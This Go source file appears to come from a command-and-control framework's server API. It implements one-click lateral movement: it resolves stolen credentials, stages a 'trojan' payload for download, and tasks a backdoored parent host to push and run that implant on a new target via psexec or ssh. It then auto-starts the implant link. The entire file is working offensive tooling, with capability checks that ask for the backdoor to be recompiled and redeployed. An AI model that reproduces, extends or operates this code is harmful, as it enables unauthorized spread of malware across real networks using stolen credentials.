package api

import (
	"context"
	"encoding/base64"
	"errors"
	"fmt"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc/codes"
	grpcstatus "google.golang.org/grpc/status"

	"xuantong/internal/fileworker/storage"
	"xuantong/pkg/model"
	"xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/workersdk"
)

// 横向投递（0xB8）与凭据本的 master 编排。
//
// 一键 jump 的链路：预检 → 铸 trojan+temp 双推送凭据 → CreateLateralLink
// （technique + exec_options，节点把叶子字节二次推送 temp 桶）→ 为 temp 对象
// 铸 PULL 凭据 → 拼装 0xB8 下发父级 → 接口即回「已受理」→ 后台轮询结果，
// 成功且 auto_start 时自动下发 0xB6。模式对齐 inject 的后台编排。

const (
	// lateralExecBuildTimeout 是投递编排的整体时限（编译 + 下发 + 等结果）。
	lateralExecBuildTimeout = 10 * time.Minute
	// lateralExecResultTimeout 是等待父级回报 0xB8 结果的时限。
	lateralExecResultTimeout = 6 * time.Minute
	lateralExecResultPoll    = 5 * time.Second
	// lateralExecPullTTL 是 temp 对象取件凭据的有效期（秒）：父级在 0xB8
	// 受理后立即拉取，10 分钟足够覆盖队列等待。
	lateralExecPullTTL = 600
	// lateralTempKeyPrefix 是 temp 桶投递对象的 key 前缀。
	lateralTempKeyPrefix = "vb-lateral-"
)

// lateralExecCredential 是请求里的凭据：内联（即用即弃）或凭据本引用。
type lateralExecCredential struct {
	Kind     string `json:"kind"` // pw / token
	Username string `json:"username"`
	Password string `json:"password"`
	CredRef  string `json:"cred_ref"` // 凭据本记录 id（kind=pw 时与内联二选一）
}

// LateralExec 一键横向投递：创建链路 + 自动投递 + 可选自动启动。
func (h *Handler) LateralExec(c *gin.Context) {
	if !h.requirePerm(c, PermHostDanger) {
		return
	}
	var params struct {
		ParentHostID string                `json:"parent_host_id"`
		Transport    string                `json:"transport"`
		Direction    string                `json:"direction"`
		TargetHost   string                `json:"target_host"`
		PipeName     string                `json:"pipe_name"`
		Port         int32                 `json:"port"`
		OS           string                `json:"os"`
		Arch         string                `json:"arch"`
		Fileworker   string                `json:"fileworker"`
		Remark       string                `json:"remark"`
		Technique    string                `json:"technique"`
		RemoteName   string                `json:"remote_name"`
		Cleanup      string                `json:"cleanup"`
		AutoStart    *bool                 `json:"auto_start"`
		SSHPort      int32                 `json:"ssh_port"`
		Credential   lateralExecCredential `json:"credential"`
	}
	_ = c.ShouldBindJSON(&params)
	parent := strings.TrimSpace(params.ParentHostID)
	technique := strings.ToLower(strings.TrimSpace(params.Technique))
	transport := strings.ToLower(strings.TrimSpace(params.Transport))
	direction := strings.ToLower(strings.TrimSpace(params.Direction))
	target := strings.TrimSpace(params.TargetHost)
	operator := h.currentUser(c)
	switch {
	case parent == "":
		failJSON(c, 400, "请选择父级主机！")
		return
	case technique != "psexec" && technique != "ssh":
		failJSON(c, 400, "投递技术必须是 psexec 或 ssh")
		return
	case transport != "smb" && transport != "tcp":
		failJSON(c, 400, "传输必须是 smb 或 tcp")
		return
	case direction != "bind" && direction != "reverse":
		failJSON(c, 400, "方向必须是 bind 或 reverse")
		return
	case target == "" || strings.ContainsAny(target, "| \t\r\n"):
		failJSON(c, 400, "目标主机非法")
		return
	}
	autoStart := params.AutoStart == nil || *params.AutoStart

	ctx, cancel := context.WithTimeout(context.Background(), lateralExecBuildTimeout)
	defer cancel()

	node, info, code, msg := h.lateralExecPreflight(ctx, parent, technique, transport, params.OS, params.Arch, params.Credential)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	if params.OS == "" {
		params.OS = info.GetOsType()
	}
	if params.Arch == "" {
		params.Arch = info.GetCpu()
	}
	fw, err := h.Registry.ResolveFile(strings.TrimSpace(params.Fileworker))
	if err != nil {
		failJSON(c, 400, "请选择在线的文件管理节点："+err.Error())
		return
	}
	// 凭据：token 形态已过预检；pw 形态解析内联或凭据本引用。
	// 凭据本引用向**所选文件节点**解析——凭据本是平台级资产，不绑监听器。
	credSeg, okCode, okMsg := h.lateralExecCredSegment(ctx, fw, params.Credential, operator)
	if okCode != 0 {
		failJSON(c, okCode, okMsg)
		return
	}
	// 双推送凭据：trojan 桶（产物登记）+ temp 桶（投递分发，绑定 vb-lateral-<link_id>）。
	linkID := randomLinkID()
	if linkID == "" {
		failJSON(c, 500, "生成 link_id 失败")
		return
	}
	grants, tempKey, err := h.mintLateralPushGrants(ctx, fw, linkID)
	if err != nil {
		failJSON(c, 500, err.Error())
		return
	}
	meta := workersdk.ParseFileMeta(fw.MetaJSON)
	pullRoute := ""
	if len(meta.Routes) > routes.IdxHTTPPull {
		pullRoute = meta.Routes[routes.IdxHTTPPull]
	}
	if pullRoute == "" {
		failJSON(c, 400, "文件管理节点缺少 HTTP 拉取路由")
		return
	}

	req := &pb.CreateLateralLinkReq{
		ParentHostId: parent, LinkId: linkID, Transport: transport, Direction: direction,
		TargetHost: target, PipeName: params.PipeName, Port: params.Port,
		Os: params.OS, Arch: params.Arch, Technique: technique, Operator: operator, Remark: params.Remark,
		Fileworker: fw.Name, FileRpcAddr: fw.Addr, FileMetaJson: fw.MetaJSON, PushGrants: grants,
		ExecOptions: &pb.LateralExecOptions{
			RemoteName: strings.TrimSpace(params.RemoteName), Cleanup: params.Cleanup,
			SelfDelete: technique == "ssh", SshPort: params.SSHPort,
			CredentialKind: params.Credential.Kind,
		},
	}
	var rsp *pb.CreateLateralLinkRsp
	err = h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		rsp, callErr = client.CreateLateralLink(ctx, req)
		return callErr
	})
	if grpcstatus.Code(err) == codes.Unimplemented {
		failJSON(c, 400, "监听器节点未升级，不支持横向链路")
		return
	}
	if err != nil {
		h.audit(c, model.AuditActionLateralExec, "host", parent, target, "横向投递失败："+err.Error(), false, err.Error())
		failJSON(c, 500, err.Error())
		return
	}
	if rsp == nil || !rsp.GetOk() {
		msg := "创建横向投递链路失败"
		if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		h.audit(c, model.AuditActionLateralExec, "host", parent, target, msg, false, msg)
		failJSON(c, 400, msg)
		return
	}
	// 铸 temp 对象 PULL 凭据并拼装 0xB8。
	grant, err := h.grantLateralPull(ctx, fw.Name, tempKey, rsp.GetFilename())
	if err != nil {
		_ = h.revokeLateralLink(context.Background(), node, linkID, operator)
		h.audit(c, model.AuditActionLateralExec, "host", parent, target, "申请投递取件凭据失败："+err.Error(), false, err.Error())
		failJSON(c, 500, "申请投递取件凭据失败："+err.Error())
		return
	}
	content := strings.Join([]string{
		"xtle1", technique, target, credSeg,
		grant.GetBeaconAddr(), pullRoute, grant.GetCredential(),
		rsp.GetFilename(), rsp.GetSha256(),
		strings.TrimSpace(params.RemoteName), params.Cleanup, linkID,
		sshPortSegment(params.SSHPort),
	}, "|")
	ok, msg, taskID := h.sendTaskEx(parent, "0xB8", content, operator)
	if !ok {
		_ = h.revokeLateralLink(context.Background(), node, linkID, operator)
		h.audit(c, model.AuditActionLateralExec, "host", parent, linkID, "下发横向投递任务失败："+msg, false, msg)
		failJSON(c, 400, msg)
		return
	}
	h.audit(c, model.AuditActionLateralExec, "host", parent, target,
		"横向投递已受理 "+linkID+"（"+technique+"，"+target+"）", true, "")
	h.recordLateralDeliveryAccepted(node, parent, target, linkID, technique, operator, autoStart)
	go h.runLateralExecPipeline(lateralExecPipeline{
		node: node, parent: parent, target: target, linkID: linkID,
		technique: technique, taskID: taskID, autoStart: autoStart, operator: operator,
	})
	c.JSON(200, gin.H{"code": 200, "message": "横向投递已受理，终态见执行日志与任务日志", "data": gin.H{
		"link_id": linkID, "object_key": rsp.GetObjectKey(), "temp_object_key": rsp.GetTempObjectKey(),
		"filename": rsp.GetFilename(), "sha256": rsp.GetSha256(), "transport": rsp.GetTransport(),
		"direction": rsp.GetDirection(), "parent_addr": rsp.GetParentAddr(), "leaf_addr": rsp.GetLeafAddr(),
	}})
}

// recordLateralDeliveryAccepted 落投递台账的「已受理」记录。
//
// 台账是拓扑视图的机器读终态来源，写失败只记系统日志——投递本身已经受理，
// 不能因为台账写不进去而让操作员看到失败。
func (h *Handler) recordLateralDeliveryAccepted(node, parent, target, linkID, technique, operator string, autoStart bool) {
	row := &model.LateralDelivery{
		LinkId: linkID, Worker: node, ParentHostId: parent, Target: target,
		Technique: technique, Operator: operator,
		State: model.LateralDeliveryAccepted, AutoStart: autoStart,
		AcceptedAt: time.Now().Unix(),
	}
	if err := model.UpsertLateralDelivery(row); err != nil {
		h.log("/c2/lateral/exec", "写投递台账失败 "+linkID+"："+err.Error())
	}
}

// recordLateralDeliveryTerminal 回写投递台账的终态。
//
// detail 取失败原因行（见 lateralFailureDetail）——与执行日志同口径，
// 不含凭据、路由或摘要。
func (h *Handler) recordLateralDeliveryTerminal(p lateralExecPipeline, state, detail string) {
	now := time.Now().Unix()
	row := &model.LateralDelivery{
		LinkId: p.linkID, Worker: p.node, ParentHostId: p.parent, Target: p.target,
		Technique: p.technique, Operator: p.operator,
		State: state, Detail: detail, AutoStart: p.autoStart,
		AcceptedAt: now, FinishedAt: now,
	}
	// 保留受理时间：终态回写不该把受理时刻改成完成时刻。
	if prev, err := model.GetLateralDelivery(p.linkID); err == nil && prev.AcceptedAt > 0 {
		row.AcceptedAt = prev.AcceptedAt
	}
	if err := model.UpsertLateralDelivery(row); err != nil {
		h.log("/c2/lateral/exec", "写投递终态台账失败 "+p.linkID+"："+err.Error())
	}
}

// lateralExecPreflight 预检父级归属、在线、caps 与平台矩阵；返回节点名与主机信息。
func (h *Handler) lateralExecPreflight(ctx context.Context, parent, technique, transport, osName, arch string, cred lateralExecCredential) (string, *pb.HostInfoMsg, int, string) {
	node, err := h.Registry.Locate(ctx, parent)
	if err != nil || node == "" {
		return "", nil, 400, "无法解析父级所属监听器节点"
	}
	var info *pb.HostInfoMsg
	if err := h.Registry.CallListener(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		info, callErr = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: parent})
		return callErr
	}); err != nil || info == nil {
		return "", nil, 400, "父级主机不可用"
	}
	if !info.GetOnline() {
		return "", nil, 400, "父级主机不在线"
	}
	if !strings.Contains(info.GetCaps(), "lateral_parent_v1") {
		return "", nil, 400, "父级未声明 lateral_parent_v1，需重新编译部署后门"
	}
	capWant := "lateral_exec_psexec_v1"
	osWant := "windows"
	if technique == "ssh" {
		capWant, osWant = "lateral_exec_ssh_v1", "linux"
	}
	if !strings.Contains(info.GetCaps(), capWant) {
		return "", nil, 400, "父级未声明 " + capWant + "，需重新编译部署后门"
	}
	if !strings.EqualFold(info.GetOsType(), osWant) {
		return "", nil, 400, technique + " 仅支持 " + osWant + " 父级（当前 " + info.GetOsType() + "）"
	}
	if osName != "" && !strings.EqualFold(osName, osWant) {
		return "", nil, 400, technique + " 仅支持 " + osWant + " 目标"
	}
	transportWant := "smb"
	if technique == "ssh" {
		transportWant = "tcp"
	}
	if transport != transportWant {
		return "", nil, 400, technique + " 投递必须配 " + transportWant + " 传输"
	}
	if cred.Kind == "token" {
		if !strings.Contains(info.GetCaps(), "token_ops_v1") {
			return "", nil, 400, "父级未声明 token_ops_v1，token 凭据形态不可用"
		}
	} else if cred.Kind != "pw" {
		return "", nil, 400, "凭据形态必须是 pw 或 token"
	}
	return node, info, 0, ""
}

// lateralExecCredSegment 解析凭据并返回 0xB8 的第 4 段。
// 内联即用即弃；credref 经**所选文件节点**的凭据本内存解析（不留存）。
//
// 凭据本是平台级资产，持有方唯一化为文件节点：解析对象与叶子载荷落点
// 同一节点，操作员心智模型一致，且任何监听器的父级都能引用同一条凭据。
func (h *Handler) lateralExecCredSegment(ctx context.Context, fw *model.Worker, cred lateralExecCredential, operator string) (string, int, string) {
	if cred.Kind == "token" {
		return "token:", 0, ""
	}
	ref := strings.TrimSpace(cred.CredRef)
	if ref != "" {
		if fw == nil {
			return "", 400, "引用凭据本需要选择文件管理节点"
		}
		// 能力探测 fail-closed：节点未自述 cred_store_v1 即拒绝，不写离线原因。
		meta := workersdk.ParseFileMeta(fw.MetaJSON)
		if !hasFeature(meta.Features, workersdk.FeatureCredStoreV1) {
			return "", 400, "文件节点未升级，不支持凭据本（请升级节点并在节点管理执行一次探活）"
		}
		var rsp *pb.CredentialSecretRsp
		err := h.Registry.CallFileOptional(ctx, fw.Name, func(client pb.FileWorkerServiceClient) error {
			var callErr error
			rsp, callErr = client.GetCredential(ctx, &pb.GetCredentialReq{Id: ref, Operator: operator})
			return callErr
		})
		if grpcstatus.Code(err) == codes.Unimplemented {
			return "", 400, "文件节点未升级，不支持凭据本"
		}
		if err != nil || rsp == nil || !rsp.GetOk() {
			msg := "解析凭据引用失败"
			if rsp != nil && rsp.GetMessage() != "" {
				msg += "：" + rsp.GetMessage()
			}
			return "", 400, msg
		}
		// v1 的投递消费方只吃口令形态：其余类型暂不支持消费。
		if kind := rsp.GetKind(); kind != "" && kind != model.CredKindPW {
			return "", 400, "该凭据类型暂不支持投递消费（当前仅支持口令形态）"
		}
		return "pw:" + base64.StdEncoding.EncodeToString([]byte(rsp.GetUsername())) + ":" +
			base64.StdEncoding.EncodeToString([]byte(rsp.GetSecret())), 0, ""
	}
	if strings.TrimSpace(cred.Username) == "" || cred.Password == "" {
		return "", 400, "请提供内联凭据（用户名+口令）或凭据本引用"
	}
	if strings.ContainsAny(cred.Username, "|") {
		return "", 400, "用户名含非法字符"
	}
	return "pw:" + base64.StdEncoding.EncodeToString([]byte(cred.Username)) + ":" +
		base64.StdEncoding.EncodeToString([]byte(cred.Password)), 0, ""
}

// mintLateralPushGrants 铸 trojan + temp 双推送凭据；temp 对象绑定
// vb-lateral-<link_id>（父级取走即删）。
func (h *Handler) mintLateralPushGrants(ctx context.Context, fw *model.Worker, linkID string) (*pb.ArtifactPushGrants, string, error) {
	grant := func(req *pb.GrantTransferReq) (*pb.GrantTransferRsp, error) {
		var rsp *pb.GrantTransferRsp
		err := h.Registry.CallFile(ctx, fw.Name, func(client pb.FileWorkerServiceClient) error {
			var err error
			rsp, err = client.GrantTransfer(ctx, req)
			return err
		})
		if err != nil {
			return nil, err
		}
		if !rsp.GetOk() {
			msg := rsp.GetMessage()
			if msg == "" {
				msg = "授权失败"
			}
			return nil, errors.New(msg)
		}
		return rsp, nil
	}
	trojan, err := grant(&pb.GrantTransferReq{
		Direction: pb.TransferDirection_TRANSFER_PUSH, Bucket: storage.BucketTrojan, TtlSeconds: 600,
	})
	if err != nil {
		return nil, "", fmt.Errorf("申请产物推送凭据失败：%w", err)
	}
	tempKey := lateralTempKeyPrefix + linkID
	transfer, err := grant(&pb.GrantTransferReq{
		Direction: pb.TransferDirection_TRANSFER_PUSH, Bucket: storage.BucketTemp,
		ObjectKey: tempKey, TtlSeconds: 600,
	})
	if err != nil {
		return nil, "", fmt.Errorf("申请投递中转推送凭据失败：%w", err)
	}
	return &pb.ArtifactPushGrants{
		BeaconAddr: trojan.GetBeaconAddr(), TrojanCredential: trojan.GetCredential(),
		// temp 凭据复用 shellcode 位：与注入分发的既有口径一致（见 GeneratePayload）。
		ShellcodeCredential: transfer.GetCredential(),
	}, tempKey, nil
}

// grantLateralPull 为 temp 投递对象铸 PULL 凭据。
func (h *Handler) grantLateralPull(ctx context.Context, fwName, objectKey, filename string) (*pb.GrantTransferRsp, error) {
	var rsp *pb.GrantTransferRsp
	err := h.Registry.CallFile(ctx, fwName, func(client pb.FileWorkerServiceClient) error {
		var err error
		rsp, err = client.GrantTransfer(ctx, &pb.GrantTransferReq{
			Direction: pb.TransferDirection_TRANSFER_PULL, Bucket: storage.BucketTemp,
			ObjectKey: objectKey, Filename: filename, TtlSeconds: lateralExecPullTTL,
		})
		return err
	})
	if err != nil {
		return nil, err
	}
	if !rsp.GetOk() {
		return nil, errors.New(rsp.GetMessage())
	}
	return rsp, nil
}

func sshPortSegment(port int32) string {
	if port <= 0 || port > 65535 {
		return ""
	}
	return fmt.Sprintf("%d", port)
}

// revokeLateralLink 撤销链路（尽力而为，用于失败回滚）。
func (h *Handler) revokeLateralLink(ctx context.Context, node, linkID, operator string) error {
	ctx, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()
	return h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
		_, err := client.RevokeLateralLink(ctx, &pb.LateralLinkReq{LinkId: linkID, Operator: operator})
		return err
	})
}

// lateralExecPipeline 是后台投递编排的参数。
type lateralExecPipeline struct {
	node, parent, target, linkID, technique, taskID string
	autoStart                                       bool
	operator                                        string
}

// runLateralExecPipeline 轮询 0xB8 结果：成功且 autoStart 时自动下发 0xB6，
// 终态写审计。失败/超时不连坐（链路留 pending 供重试）。
func (h *Handler) runLateralExecPipeline(p lateralExecPipeline) {
	defer func() {
		if r := recover(); r != nil {
			h.log("/c2/lateral/exec", "投递编排 panic："+fmt.Sprint(r))
			model.AuditLog(model.AuditRecord{
				Username: p.operator, Action: model.AuditActionLateralExec, TargetType: "host",
				TargetId: p.parent, Content: "横向投递 " + p.linkID + " 编排内部异常", Result: "false",
			})
		}
	}()
	result, found := h.waitLateralExecResult(p.node, p.parent, p.taskID)
	record := model.AuditRecord{
		Username: p.operator, Action: model.AuditActionLateralExec, TargetType: "host",
		TargetId: p.parent, Content: "横向投递 " + p.linkID + "（" + p.technique + " → " + p.target + "）",
	}
	if !found {
		record.Content += "：等待结果超时（任务可能仍在执行，请查看任务日志）"
		record.Result = "false"
		model.AuditLog(record)
		h.recordLateralDeliveryTerminal(p, model.LateralDeliveryTimeout, "等待结果超时（任务可能仍在执行）")
		return
	}
	if !lateralExecSucceeded(result) {
		detail := lateralFailureDetail(result)
		record.Content += "：失败——" + detail
		record.Result = "false"
		model.AuditLog(record)
		h.recordLateralDeliveryTerminal(p, model.LateralDeliveryFailed, detail)
		return
	}
	record.Content += "：投递成功"
	record.Result = "true"
	model.AuditLog(record)
	h.recordLateralDeliveryTerminal(p, model.LateralDeliverySucceeded, "投递成功")
	if !p.autoStart {
		return
	}
	// 自动启动：取 0xB6 内容并下发（与 LateralStart 同构）。
	startCtx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	var task *pb.LateralTaskRsp
	err := h.Registry.CallListenerOptional(startCtx, p.node, func(client pb.ListenerWorkerServiceClient) error {
		var callErr error
		task, callErr = client.GetLateralTask(startCtx, &pb.LateralLinkReq{LinkId: p.linkID})
		return callErr
	})
	if err != nil || task == nil || !task.GetOk() {
		msg := "取链路任务失败"
		if task != nil && task.GetMessage() != "" {
			msg = task.GetMessage()
		}
		h.log("/c2/lateral/exec", "自动启动失败 "+p.linkID+"："+msg)
		return
	}
	if ok, msg, _ := h.sendTaskEx(p.parent, "0xB6", task.GetContent(), p.operator); ok {
		h.log("/c2/lateral/exec", "投递成功后已自动启动链路 "+p.linkID)
	} else {
		h.log("/c2/lateral/exec", "自动下发 0xB6 失败 "+p.linkID+"："+msg)
	}
}

// waitLateralExecResult 轮询任务结果直到非空或超时。
func (h *Handler) waitLateralExecResult(node, parent, taskID string) (string, bool) {
	if taskID == "" {
		return "", false
	}
	deadline := time.Now().Add(lateralExecResultTimeout)
	for time.Now().Before(deadline) {
		time.Sleep(lateralExecResultPoll)
		ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
		var list *pb.TaskResultList
		err := h.Registry.CallListenerOptional(ctx, node, func(client pb.ListenerWorkerServiceClient) error {
			var callErr error
			list, callErr = client.GetTaskResults(ctx, &pb.TaskQueryReq{HostId: parent, TaskId: taskID})
			return callErr
		})
		cancel()
		if err != nil || list == nil {
			continue
		}
		for _, r := range list.GetResults() {
			if r.GetId() == taskID && strings.TrimSpace(r.GetResult()) != "" {
				return r.GetResult(), true
			}
		}
	}
	return "", false
}

// lateralExecSucceeded 判定 0xB8 结果是否成功：后门只有成功路径才在末行
// 追加「待启动（0xB6）」，失败路径一律提前 return，不会走到这一行。
//
// 不能再用「结果里含『失败』」做否决：psexec 成功时也会如实回报
// 「载荷文件清理：尽力删除失败（映像锁，运行期常态）」，按子串否决会把
// 成功投递误判成失败、吞掉自动 0xB6（Windows 实机验证发现）。
func lateralExecSucceeded(result string) bool {
	return strings.Contains(result, "待启动（0xB6）")
}

func firstLine(s string) string {
	if i := strings.Index(s, "\n"); i > 0 {
		return s[:i]
	}
	return s
}

// lateralFailureDetail 从 0xB8 的多行结果里取可读的失败结论。
//
// 结果首行是投递序言（「横向投递(psexec)开始：…」），失败原因在其后的
// 「投递失败：…」行——实机验证发现按首行落台账时，拓扑与审计只显示序言，
// 操作员看不到失败在哪。这里取第一条含「失败」的非空行；没有就回落到末行，
// 再回落到首行。结果正文本身不含凭据/路由/摘要，结论因此天然脱敏。
func lateralFailureDetail(s string) string {
	last := ""
	for _, line := range strings.Split(s, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		last = line
		if strings.Contains(line, "失败") {
			return line
		}
	}
	if last != "" {
		return last
	}
	return firstLine(s)
}
